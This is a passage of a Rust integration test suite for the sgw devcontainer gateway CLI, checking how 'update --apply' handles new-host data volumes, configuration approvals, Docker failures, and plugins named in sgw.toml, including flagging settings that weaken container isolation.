            "the gateway's data volume gateway-data-sgw-sample was not there when checked, and the one there now is not labelled as compose project upd_devcontainer's",
        ),
        (
            "FAKE_VOLUME_APPEARS",
            "the gateway's data volume gateway-data-sgw-sample was not there when checked, and the one there now is not labelled as compose project upd_devcontainer's",
        ),
    ] {
        let f = fixture();
        let dir = new_host_project(&f, true);
        let run = |extra: &[&str]| {
            let mut args = vec!["update", "--apply", "--offline", "--yes"];
            args.extend_from_slice(extra);
            let mut c = new_host_cmd(&f, &dir, &args);
            c.env(env, "1");
            c.output().unwrap()
        };
        let h = approve_hash(&text(&run(&[])).1);
        // a new host again (FAKE_VOLUME_APPEARS made it at the first look)
        let _ = std::fs::remove_file(format!("{}.vol-gateway-data-sgw-sample", f.log.display()));
        let sha = sha256_hex(CFG_A)[..24].to_string();
        let out = run(&["--approve", &h, "--approve-config", &sha]);
        let (stdout, stderr) = text(&out);
        // another's volume: the run goes on, and fails, naming it in what is left
        let refused = matches!(env, "FAKE_CREATE_RACE" | "FAKE_VOLUME_APPEARS");
        assert_eq!(
            out.status.code(),
            Some(if refused { 1 } else { 0 }),
            "{env}: {stdout}{stderr}"
        );
        assert_eq!(
            stdout.contains("  - the gateway's data volume gateway-data-sgw-sample is not this project's, so nothing was recorded in it: see what made it (docker volume inspect gateway-data-sgw-sample); if it is not yours, docker volume rm gateway-data-sgw-sample, then sgw update --apply"),
            refused,
            "{env}: {stdout}"
        );
        assert!(
            stderr.contains(&format!(
                "The approval could not be recorded, so it will be asked again next time: {why}"
            )),
            "{env}: {stderr}"
        );
        assert!(!stderr.contains("is not there yet"), "{env}: {stderr}");
        assert!(!stdout.contains("Made the gateway's data volume"), "{env}: {stdout}");
        assert!(oneshot_line(&log(&f), "add").is_none(), "{env}: {}", log(&f));
        // docker not answering, the configuration cannot be read either: said so before asking
        let config = if env == "FAKE_VOLUME_UNANSWERED" {
            format!("The configurations in the gateway's data volume cannot be read or recorded ({why}")
        } else {
            format!("The configuration could not be recorded, so the gateway goes on running what it ran and the next run asks again: {why}")
        };
        assert!(stderr.contains(&config), "{env}: {stderr}");
        assert_eq!(running_config(&f), None, "{env}");
    }
}

/// #899: the volume made, then the approval's own record fails (the database full): the record's
/// message as before, and the configuration recorded in the volume all the same.
#[test]
fn update_apply_on_a_new_host_keeps_the_record_s_own_failure() {
    let f = fixture();
    let dir = new_host_project(&f, true);
    let run = |extra: &[&str]| {
        let mut args = vec!["update", "--apply", "--offline", "--yes"];
        args.extend_from_slice(extra);
        let mut c = new_host_cmd(&f, &dir, &args);
        c.env("FAKE_ADD_FAIL", "1");
        c.output().unwrap()
    };
    let h = approve_hash(&text(&run(&[])).1);
    let sha = sha256_hex(CFG_A)[..24].to_string();
    let out = run(&["--approve", &h, "--approve-config", &sha]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("Made the gateway's data volume gateway-data-sgw-sample"),
        "{stdout}"
    );
    assert!(
        stderr.contains(
            "The approval could not be recorded, so it will be asked again next time: docker run "
        ) && stderr.contains(" exited 1: disk full"),
        "{stderr}"
    );
    assert!(
        stdout.contains("Configuration approved as version 1"),
        "{stdout}"
    );
    assert_eq!(volume_creates(&f).len(), 1);
}

/// #899: no Docker at all: said as docker not answering, never as a volume not there; nothing
/// made or written.
#[test]
fn update_apply_on_a_new_host_without_docker_says_so() {
    let f = fixture();
    let dir = new_host_project(&f, true);
    let post_create =
        std::fs::read_to_string(dir.join(".devcontainer/scripts/post-create.sh")).unwrap();
    let out = new_host_cmd(&f, &dir, &["update", "--apply", "--offline", "--yes"])
        .env("FAKE_DOCKER_DOWN", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("Cannot connect to the Docker daemon"),
        "{stderr}"
    );
    assert!(!stderr.contains("is not there yet"), "{stderr}");
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert_eq!(
        std::fs::read_to_string(dir.join(".devcontainer/scripts/post-create.sh")).unwrap(),
        post_create
    );
}

/// #899: the project's files give the gateway's /data another volume than sgw's: the approvals'
/// volume, which the next start would not mount, is not made (as before: not recorded).
#[test]
fn update_apply_makes_no_volume_the_next_start_would_not_mount() {
    let f = fixture();
    let dir = new_host_project(&f, true);
    let mut merged: serde_json::Value =
        serde_json::from_str(&compose_fixture("unsafe-a.json")).unwrap();
    merged["volumes"]["gateway-data"]["name"] = "gateway-data-mine".into();
    let merged = merged.to_string();
    let run = |extra: &[&str]| {
        let mut args = vec!["update", "--apply", "--offline", "--yes"];
        args.extend_from_slice(extra);
        let mut c = new_host_cmd(&f, &dir, &args);
        c.env("FAKE_COMPOSE_JSON", &merged);
        c.output().unwrap()
    };
    let h = approve_hash(&text(&run(&[])).1);
    let sha = sha256_hex(CFG_A)[..24].to_string();
    let out = run(&["--approve", &h, "--approve-config", &sha]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stderr.contains("The approval could not be recorded, so it will be asked again next time: the gateway's data volume gateway-data-sgw-sample is not there yet"),
        "{stderr}"
    );
    assert!(volume_creates(&f).is_empty(), "{}", log(&f));
    assert_eq!(running_config(&f), None);
}

/// #899: gateway-data keeps its name, but the gateway's /data is another volume key of the
/// project's: the approvals' volume, which the next start would not mount, is not made; nor is
/// an external one (compose never makes it). With the files current, nothing is asked either
/// (the check would make nothing).
#[test]
fn update_apply_makes_no_volume_for_another_data_source_or_an_external_one() {
    let mut other: serde_json::Value =
        serde_json::from_str(&compose_fixture("unsafe-a.json")).unwrap();
    other["volumes"]["mine"] = serde_json::json!({"name": "mine-data"});
    for m in other["services"]["sekimore-gw"]["volumes"]
        .as_array_mut()
        .unwrap()
    {
        if m["target"] == "/data" {
            m["source"] = "mine".into();
        }
    }
    let mut external: serde_json::Value =
        serde_json::from_str(&compose_fixture("unsafe-a.json")).unwrap();
    external["volumes"]["gateway-data"]["external"] = true.into();
    for merged in [other.to_string(), external.to_string()] {
        let f = fixture();
        let dir = new_host_project(&f, true);
        let run = |extra: &[&str]| {
            let mut args = vec!["update", "--apply", "--offline", "--yes"];
            args.extend_from_slice(extra);
            let mut c = new_host_cmd(&f, &dir, &args);
            c.env("FAKE_COMPOSE_JSON", &merged);
            c.output().unwrap()
        };
        let h = approve_hash(&text(&run(&[])).1);
        let sha = sha256_hex(CFG_A)[..24].to_string();
        let out = run(&["--approve", &h, "--approve-config", &sha]);
        let (stdout, stderr) = text(&out);
        assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
        assert!(
            stderr.contains("The approval could not be recorded, so it will be asked again next time: the gateway's data volume gateway-data-sgw-sample is not there yet"),
            "{stderr}"
        );
        assert!(volume_creates(&f).is_empty(), "{}", log(&f));
        // now current: not asked at every run, and the dry run says the same
        fresh_log(&f);
        let out = run(&[]);
        let (stdout, stderr) = text(&out);
        assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
        assert!(stdout.contains("Everything is up to date."), "{stdout}");
        assert!(!log(&f).contains("run --rm"), "{}", log(&f));
        let out = new_host_cmd(&f, &dir, &["update", "--offline"])
            .env("FAKE_COMPOSE_JSON", &merged)
            .output()
            .unwrap();
        let (stdout, _) = text(&out);
        assert!(stdout.contains("Everything is up to date."), "{stdout}");
        assert!(!stdout.contains("approved no configuration"), "{stdout}");
    }
}

/// #899: a config.yml with no configuration in it (`{}`, `---`, comments): nothing to approve, so
/// with the volume there and the files current nothing is checked, and the dry run says current.
#[test]
fn an_empty_config_yml_leaves_a_current_project_current() {
    for empty in ["{}\n", "---\n", "# nothing yet\n"] {
        let f = fixture();
        let dir = new_host_project(&f, false);
        std::fs::write(dir.join(".devcontainer/config/config.yml"), empty).unwrap();
        fresh_log(&f);
        for args in [
            &["update", "--offline"][..],
            &["update", "--apply", "--offline", "--yes"],
        ] {
            let out = new_host_cmd(&f, &dir, args)
                .env_remove("FAKE_NO_VOLUME")
                .output()
                .unwrap();
            let (stdout, stderr) = text(&out);
            assert_eq!(
                out.status.code(),
                Some(0),
                "{empty:?} {args:?}: {stdout}{stderr}"
            );
            assert!(stdout.contains("Everything is up to date."), "{stdout}");
            assert!(!stdout.contains("approved no configuration"), "{stdout}");
        }
        assert!(!log(&f).contains("run --rm"), "{empty:?}: {}", log(&f));
    }
}

/// #899: config.yml approved on this host, then the data volume removed (`docker volume rm`):
/// the files current, the check runs all the same, and the volume is made again with version 1.
#[test]
fn update_apply_after_the_data_volume_was_removed_records_again() {
    let f = fixture();
    let dir = new_host_project(&f, false);
    let run = |extra: &[&str]| {
        let mut args = vec!["update", "--apply", "--offline", "--yes"];
        args.extend_from_slice(extra);
        new_host_cmd(&f, &dir, &args).output().unwrap()
    };
    let h = approve_hash(&text(&run(&[])).1);
    let sha = sha256_hex(CFG_A)[..24].to_string();
    let out = run(&["--approve", &h, "--approve-config", &sha]);
    assert!(out.status.success(), "{}", text(&out).1);
    // the volume gone, and with it what the fake keeps in it
    for kept in ["vol-gateway-data-sgw-sample", "db", "approved"] {
        let _ = std::fs::remove_file(format!("{}.{kept}", f.log.display()));
    }
    fresh_log(&f);
    let out = run(&[]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(stderr.contains("Approve them with: "), "{stderr}");
    let out = run(&["--approve", &h, "--approve-config", &sha]);
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(0), "{stdout}{stderr}");
    assert!(
        stdout.contains("Made the gateway's data volume"),
        "{stdout}"
    );
    assert!(
        stdout.contains("Configuration approved as version 1"),
        "{stdout}"
    );
    assert_eq!(running_config(&f), Some((1, CFG_A.to_string())));
    // the gateway runs (the fake's): it is restarted to run it
    assert!(
        stdout.contains("  - run the configuration approved above: sgw restart"),
        "{stdout}"
    );
}

/// #899: offline on a new host without the gateway's image (none from its registry here): the
/// approvals cannot be written, so nothing is asked, made or written.
#[test]
fn update_apply_on_a_new_host_without_the_gateway_image_makes_nothing() {
    let f = fixture();
    let dir = new_host_project(&f, true);
    let out = new_host_cmd(&f, &dir, &["update", "--apply", "--offline", "--yes"])
        .env("FAKE_NO_DIGEST", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert!(volume_creates(&f).is_empty(), "{}", log(&f));
    assert!(!log(&f).contains("run --rm"), "{}", log(&f));
}

// ---- #908: sgw.toml's plugins on a host that has not installed them ----------------------------

/// #908: `sgw <args>` on the fixture's project as a new host runs it: sgw's files read by the
/// real Compose (the plugins file among those the containers were made with), no gateway data
/// volume until `update --apply` makes it, the gateway image one with approved configurations.
fn plugins_host_cmd(f: &Fixture, docker: &Path, args: &[&str]) -> Command {
    let mut c = sgw(f, args);
    c.env("FAKE_REAL_DOCKER", docker)
        .env(
            "FAKE_CONFIG_FILES",
            "docker-compose.yml,docker-compose.relay.yml,docker-compose.plugins.yml,compose.local.yml",
        )
        .env("FAKE_PER_SERVICE", "1")
        .env("FAKE_NO_VOLUME", "1")
        .env("FAKE_DATA_VOLUME", "gateway-data-sample")
        .env_remove("FAKE_NO_CONFIG_APPROVALS")
        // the host's value would win over .env's
        .env_remove("DEVCONTAINER_ID")
        .env_remove("SEKIMORE_SECRET_ENV")
        .env("USER", "alice");
    c
}

/// `plugins_host_cmd` without a terminal: (code, stdout, stderr).
fn plugins_host_run(f: &Fixture, docker: &Path, args: &[&str]) -> (Option<i32>, String, String) {
    let mut all = vec!["--no-tty"];
    all.extend(args);
    let out = plugins_host_cmd(f, docker, &all).output().unwrap();
    let (stdout, stderr) = text(&out);
    (out.status.code(), stdout, stderr)
}

/// #908: a project another host installed confluence and jira in (sgw.toml and the plugins file
/// committed), cloned on this host: `sgw init`'s files, config.yml, and compose.local.yml giving
/// dev one setting that weakens isolation (so there is always something to approve).
fn two_plugins_elsewhere(f: &Fixture) {
    let there = fixture();
    init_here(&there);
    assert_eq!(plugin(&there, &["install", "confluence"]).0, Some(0));
    assert_eq!(plugin(&there, &["install", "jira"]).0, Some(0));
    init_here(f);
    for rel in ["sgw.toml", PLUGINS_FILE] {
        std::fs::copy(there.project.join(rel), f.project.join(rel)).unwrap();
    }
    let cfg = f.project.join(".devcontainer/config");
    std::fs::create_dir_all(&cfg).unwrap();
    std::fs::write(cfg.join("config.yml"), CFG_A).unwrap();
    std::fs::write(
        f.project.join(".devcontainer/compose.local.yml"),
        "services:\n  dev:\n    cap_add: [SYS_PTRACE]\n",
    )
    .unwrap();
}

/// The short hash of the settings sgw said: as asked (`… own files (<hash>):`) or as approved.
fn said_hash(said: &str) -> String {
    for (open, close) in [
        ("against sgw's own files (", "):"),
        ("isolation: approved (", ")."),
    ] {
        if let Some(at) = said.find(open) {
            let rest = &said[at + open.len()..];
            return rest[..rest.find(close).expect(said)].to_string();
        }
    }
    panic!("no hash in: {said}")
}

/// The lines of the compose settings sgw said, without what follows them (config.yml's).
fn settings_lines(said: &str) -> Vec<&str> {
    let at = said
        .find("Compose settings that weaken isolation, against")
        .expect(said);
    said[at..]
        .lines()
        .skip(1)
        .take_while(|l| l.starts_with("  + ") || l.starts_with("  - "))
        .collect()
}

const PLUGIN_LINES: [&str; 2] = [
    "  confluence: confluence (confluence@gateway)",
    "  jira: jira (jira@gateway)",
];

/// #908: on a new host, answered yes: the plugins are installed here before the settings are
/// checked, so update --apply approves the set restart and verify read afterwards (one hash,
/// asked once), and verify passes the item.
#[test]
fn update_apply_installs_sgw_toml_s_plugins_when_told_and_approves_what_restart_reads() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    two_plugins_elsewhere(&f);
    let (shown, stderr, code) = in_terminal(
        plugins_host_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]),
        "y\ny\ny\n",
    );
    assert_eq!(code, Some(0), "{shown}{stderr}");
    let ask = shown
        .find("Install these plugins on this host? [y/N] ")
        .expect(&shown);
    let settings = shown
        .find("Compose settings that weaken isolation")
        .expect(&shown);
    assert!(ask < settings, "{shown}");
    for l in PLUGIN_LINES {
        assert!(shown.contains(&format!("{l}\n")), "{l}: {shown}");
    }
    assert!(
        shown.contains("Installed on this host: confluence, jira"),
        "{shown}"
    );
    // the plugins are sgw's: only the project's own setting is asked
    assert_eq!(
        settings_lines(&shown),
        ["  + dev cap_add SYS_PTRACE"],
        "{shown}"
    );
    assert!(!shown.contains("Not installed"), "{shown}");
    let approved = said_hash(&shown);
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(!stdout.contains("not installed on this host"), "{stdout}");

    let (code, stdout, stderr) = plugins_host_run(&f, &docker, &["restart"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert_eq!(said_hash(&stdout), approved, "{stdout}");
    assert!(!stderr.contains("--approve"), "{stderr}");
    let (_, stdout, stderr) = plugins_host_run(&f, &docker, &["verify"]);
    let item = stdout
        .find("== compose: settings that weaken isolation")
        .or_else(|| stdout.find("compose: settings that weaken isolation"))
        .expect(&stdout);
    let item = &stdout[item..];
    let item = &item[..item.find("configuration: the gateway runs").expect(item)];
    assert!(
        item.contains("WARN: approved on this host: the settings above weaken isolation")
            && !item.contains("FAIL"),
        "{item}{stderr}"
    );
    assert_eq!(diff_lines(item), ["  + dev cap_add SYS_PTRACE"], "{item}");
}

/// #908: answered no, and without a terminal: nothing is installed, the plugins' services are
/// the project's and asked about as before (the hash restart asks for), and the run says which
/// commands install them.
#[test]
fn update_apply_not_told_to_install_keeps_the_plugins_the_project_s() {
    let Some(docker) = real_docker() else { return };
    for terminal in [true, false] {
        let f = fixture();
        two_plugins_elsewhere(&f);
        let (shown, code) = if terminal {
            let (shown, stderr, code) = in_terminal(
                plugins_host_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]),
                "n\nn\n",
            );
            assert!(
                shown.contains("Install these plugins on this host? [y/N] "),
                "{shown}"
            );
            (format!("{shown}{stderr}"), code)
        } else {
            let (code, stdout, stderr) =
                plugins_host_run(&f, &docker, &["update", "--apply", "--yes", "--offline"]);
            assert!(!stdout.contains("[y/N]"), "{stdout}");
            (format!("{stdout}{stderr}"), code)
        };
        assert_eq!(code, Some(1), "{terminal}: {shown}");
        for l in PLUGIN_LINES {
            assert!(shown.contains(&format!("{l}\n")), "{l}: {shown}");
        }
        assert!(
            shown.contains(
                "Not installed: their services are asked about below as the project's. To install \
                 them on this host: sgw plugin install confluence; sgw plugin install jira"
            ),
            "{shown}"
        );
        let lines = settings_lines(&shown);
        assert!(lines.contains(&"  + dev cap_add SYS_PTRACE"), "{shown}");
        for svc in ["sekimore-confluence", "sekimore-jira"] {
            assert!(
                lines.iter().any(
                    |l| l.starts_with(&format!("  + {svc} image ghcr.io/amakata/sekimore-gw:"))
                ),
                "{svc}: {shown}"
            );
        }
        let (_, stdout, _) = plugin(&f, &["list"]);
        assert!(
            stdout
                .contains("not installed on this host (sgw.toml has it): sgw plugin install jira"),
            "{stdout}"
        );
        // what restart asks is what update --apply asked
        let (code, stdout, stderr) = plugins_host_run(&f, &docker, &["restart"]);
        assert_eq!(code, Some(1), "{stdout}{stderr}");
        assert_eq!(
            said_hash(&stderr),
            said_hash(&shown),
            "{terminal}: {stderr}"
        );
    }
}

/// #908: a plugin line dev added to sgw.toml (this host installed confluence only) is listed and
/// asked about, never installed without a yes; a source outside the gateway's kinds is neither
/// offered nor given an install command.
#[test]
fn a_plugin_dev_added_to_sgw_toml_is_asked_about_and_installed_only_on_yes() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    two_plugins_elsewhere(&f);
    assert_eq!(plugin(&f, &["install", "confluence"]).0, Some(0));
    let toml = f.project.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    assert!(text.contains("\"jira\" = \"jira@gateway\""), "{text}");
    std::fs::write(
        &toml,
        text.replace("[plugins]\n", "[plugins]\n\"evil\" = \"elsewhere@1.0\"\n"),
    )
    .unwrap();
    let (shown, stderr, code) = in_terminal(
        plugins_host_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]),
        "n\nn\n",
    );
    assert_eq!(code, Some(1), "{shown}{stderr}");
    assert!(shown.contains(&format!("{}\n", PLUGIN_LINES[1])), "{shown}");
    assert!(!shown.contains(PLUGIN_LINES[0]), "{shown}");
    assert!(
        !shown.contains("evil") && !stderr.contains("evil"),
        "{shown}{stderr}"
    );
    assert!(
        shown.contains("To install them on this host: sgw plugin install jira\n"),
        "{shown}"
    );
    let lines = settings_lines(&shown);
    assert!(
        lines
            .iter()
            .any(|l| l.starts_with("  + sekimore-jira image ")),
        "{shown}"
    );
    assert!(
        !lines.iter().any(|l| l.contains("sekimore-confluence")),
        "{shown}"
    );
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(stdout.contains("sgw plugin install jira"), "{stdout}");
    // restart still takes it as the project's
    let (code, stdout, stderr) = plugins_host_run(&f, &docker, &["restart"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        diff_lines(&stderr)
            .iter()
            .any(|l| l.starts_with("  + sekimore-jira image ")),
        "{stderr}"
    );
    // told yes: installed, and sgw's from then on
    let (shown, stderr, code) = in_terminal(
        plugins_host_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]),
        "y\ny\ny\n",
    );
    assert_eq!(code, Some(0), "{shown}{stderr}");
    assert!(shown.contains("Installed on this host: jira"), "{shown}");
    assert_eq!(
        settings_lines(&shown),
        ["  + dev cap_add SYS_PTRACE"],
        "{shown}"
    );
}

/// #908: the plugins file edited by hand is still the project's change after update --apply
/// installed the plugins: restart compares it with what sgw writes for the recorded plugins.
#[test]
fn a_hand_edited_plugins_file_still_shows_after_the_plugins_are_installed() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    two_plugins_elsewhere(&f);
    let (shown, stderr, code) = in_terminal(
        plugins_host_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]),
        "y\ny\ny\n",
    );
    assert_eq!(code, Some(0), "{shown}{stderr}");
    let file = f.project.join(PLUGINS_FILE);
    let text = std::fs::read_to_string(&file).unwrap();
    let edited = text.replacen(
        "    restart: unless-stopped\n",
        "    restart: unless-stopped\n    privileged: true\n",
        1,
    );
    assert_ne!(edited, text);
    std::fs::write(&file, edited).unwrap();
    let (code, stdout, stderr) = plugins_host_run(&f, &docker, &["restart"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert_eq!(
        diff_lines(&stderr),
        [
            "  + dev cap_add SYS_PTRACE",
            "  + sekimore-confluence privileged true"
        ],
        "{stderr}"
    );
}

/// #908: sgw.toml spelling a plugin bare (`"jira" = "jira"`, the gateway's version): offered as
/// `jira@gateway` is, the command printed installs it, and answered yes the approval is the set
/// restart reads.
#[test]
fn a_bare_plugin_spec_is_offered_and_its_install_command_works() {
    let Some(docker) = real_docker() else { return };
    let bare = |f: &Fixture| {
        let toml = f.project.join("sgw.toml");
        let text = std::fs::read_to_string(&toml).unwrap();
        assert!(text.contains("\"jira\" = \"jira@gateway\""), "{text}");
        std::fs::write(
            &toml,
            text.replace("\"jira\" = \"jira@gateway\"", "\"jira\" = \"jira\""),
        )
        .unwrap();
    };
    // no terminal: listed, and the command it prints works
    let f = fixture();
    two_plugins_elsewhere(&f);
    bare(&f);
    let (code, stdout, stderr) =
        plugins_host_run(&f, &docker, &["update", "--apply", "--yes", "--offline"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(stdout.contains("  jira: jira (jira)\n"), "{stdout}");
    assert!(
        stdout.contains(
            "To install them on this host: sgw plugin install confluence; sgw plugin install jira\n"
        ),
        "{stdout}"
    );
    let (code, stdout, stderr) = plugin(&f, &["install", "jira"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(
        !stdout.contains("sgw plugin install jira")
            && stdout.contains("sgw plugin install confluence"),
        "{stdout}"
    );
    let (code, stdout, stderr) = plugins_host_run(&f, &docker, &["restart"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    let lines = diff_lines(&stderr);
    assert!(
        !lines.iter().any(|l| l.contains("sekimore-jira")),
        "{stderr}"
    );
    assert!(
        lines.iter().any(|l| l.contains("sekimore-confluence")),
        "{stderr}"
    );

    // answered yes: installed, and restart reads the set approved
    let f = fixture();
    two_plugins_elsewhere(&f);
    bare(&f);
    let (shown, stderr, code) = in_terminal(
        plugins_host_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]),
        "y\ny\ny\n",
    );
    assert_eq!(code, Some(0), "{shown}{stderr}");
    assert!(
        shown.contains("Installed on this host: confluence, jira"),
        "{shown}"
    );
    assert_eq!(
        settings_lines(&shown),
        ["  + dev cap_add SYS_PTRACE"],
        "{shown}"
    );
    let (code, stdout, stderr) = plugins_host_run(&f, &docker, &["restart"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert_eq!(said_hash(&stdout), said_hash(&shown), "{stdout}");
    // nothing left to install: the record holds both, either spelling
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(!stdout.contains("not installed on this host"), "{stdout}");
}

/// #908: yes to the plugins, then no to the settings: the run stops, and this host's record is
/// as it was (nothing installed, restart still asks about their services).
#[test]
fn plugins_said_yes_to_are_not_installed_when_the_settings_are_declined() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    two_plugins_elsewhere(&f);
    // this host's record of the installed plugins (the record also takes the project's id on
    // this first start, which is not the plugins')
    let record = || -> Vec<serde_json::Value> {
        std::fs::read_dir(f._tmp.path().join("host-config/sgw/projects"))
            .map(|d| {
                d.filter_map(Result::ok)
                    .filter(|e| e.path().extension().is_some_and(|x| x == "json"))
                    .map(|e| {
                        let v: serde_json::Value =
                            serde_json::from_str(&std::fs::read_to_string(e.path()).unwrap())
                                .unwrap();
                        v["record"]["plugins"].clone()
                    })
                    .collect()
            })
            .unwrap_or_default()
    };
    let before = record();
    assert!(!before.is_empty());
    let (shown, stderr, code) = in_terminal(
        plugins_host_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]),
        "y\nn\n",
    );
    assert_eq!(code, Some(1), "{shown}{stderr}");
    assert!(
        shown.contains("Install these plugins on this host? [y/N] "),
        "{shown}"
    );
    assert!(!shown.contains("Installed on this host"), "{shown}{stderr}");
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert_eq!(record(), before);
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(stdout.contains("sgw plugin install jira"), "{stdout}");
    let (code, stdout, stderr) = plugins_host_run(&f, &docker, &["restart"]);
    assert_eq!(code, Some(1), "{stdout}{stderr}");
    assert!(
        diff_lines(&stderr)
            .iter()
            .any(|l| l.starts_with("  + sekimore-jira image ")),
        "{stderr}"
    );
}

/// #908: yes to the plugins and to the settings, then the run fails writing sgw's files (a
/// directory of them made a link): it ends in an error, and this host's record does not say the
/// plugins are installed.
#[test]
fn plugins_said_yes_to_are_not_installed_when_the_run_fails_after() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    two_plugins_elsewhere(&f);
    // something to write (post-create.sh as an older sgw wrote it), in a directory made a link
    let scripts = f.project.join(".devcontainer/scripts");
    let elsewhere = f._tmp.path().join("scripts-elsewhere");
    std::fs::rename(&scripts, &elsewhere).unwrap();
    std::os::unix::fs::symlink(&elsewhere, &scripts).unwrap();
    let older = "#!/bin/sh\n# post-create of an older version\n";
    std::fs::write(elsewhere.join("post-create.sh"), older).unwrap();
    record(
        &f.project,
        ".devcontainer/scripts/post-create.sh",
        &sha(older),
    );
    let (shown, stderr, code) = in_terminal(
        plugins_host_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]),
        "y\ny\ny\n",
    );
    assert_ne!(code, Some(0), "{shown}{stderr}");
    assert!(stderr.contains("is a link"), "{shown}{stderr}");
    // after both were approved: the old order had recorded the plugins by then
    assert!(
        shown.contains("Configuration approved as version 1"),
        "{shown}"
    );
    assert!(
        shown.contains("Install these plugins on this host? [y/N] "),
        "{shown}"
    );
    assert!(!shown.contains("Installed on this host"), "{shown}");
    let (_, stdout, _) = plugin(&f, &["list"]);
    assert!(
        stdout.contains("sgw plugin install confluence")
            && stdout.contains("sgw plugin install jira"),
        "{stdout}"
    );
}

/// #908: a move to a newer gateway, answered yes: the recreate that follows reads the set
/// update --apply approved (not asked again), and so does restart.
#[test]
fn a_gateway_move_with_plugins_installed_on_yes_recreates_on_the_approved_set() {
    let Some(docker) = real_docker() else { return };
    let f = fixture();
    two_plugins_elsewhere(&f);
    let own = env!("CARGO_PKG_VERSION");
    let (a, b, _, _) = own_version();
    let old = format!("{a}.{b}.0-alpha.1");
    let moved = [
        ".devcontainer/docker-compose.yml",
        ".devcontainer/docker-compose.relay.yml",
        ".devcontainer/Dockerfile",
        PLUGINS_FILE,
    ];
    for file in moved {
        let path = f.project.join(file);
        let text = std::fs::read_to_string(&path).unwrap();
        let text = text
            .replace(&format!("sekimore-gw:{own}"), &format!("sekimore-gw:{old}"))
            .replace(
                &format!("sgw-devcontainer-base:{own}"),
                &format!("sgw-devcontainer-base:{old}"),
            );
        std::fs::write(&path, &text).unwrap();
        record(&f.project, file, &sha(&text));
    }
    let toml = f.project.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap();
    std::fs::write(
        &toml,
        text.replace(
            &format!("version = \"{own}\""),
            &format!("version = \"{old}\""),
        ),
    )
    .unwrap();
    let (shown, stderr, code) = in_terminal(
        plugins_host_cmd(&f, &docker, &["update", "--apply", "--yes", "--offline"]),
        "y\ny\ny\n",
    );
    let all = format!("{shown}{stderr}");
    assert_eq!(code, Some(0), "{all}");
    assert!(
        all.contains(&format!("gateway {old}")) || all.contains(&format!("{old} ")),
        "{all}"
    );
    assert!(
        shown.contains("Installed on this host: confluence, jira"),
        "{all}"
    );
    assert_eq!(
        settings_lines(&shown),
        ["  + dev cap_add SYS_PTRACE"],
        "{all}"
    );
    // asked once: the recreate's check found the same set
    assert_eq!(
        all.matches("Compose settings that weaken isolation, against")
            .count(),
        1,
        "{all}"
    );
    for not in [
        "changed while",
        "recreate the gateway: sgw recreate",
        "Approve these settings for proj? [y/N] Approve",
    ] {
        assert!(!all.contains(not), "{not}: {all}");
    }
    assert!(log(&f).contains("--force-recreate"), "{}", log(&f));
    let (code, stdout, stderr) = plugins_host_run(&f, &docker, &["restart"]);
    assert_eq!(code, Some(0), "{stdout}{stderr}");
    assert_eq!(said_hash(&stdout), said_hash(&shown), "{stdout}");
}
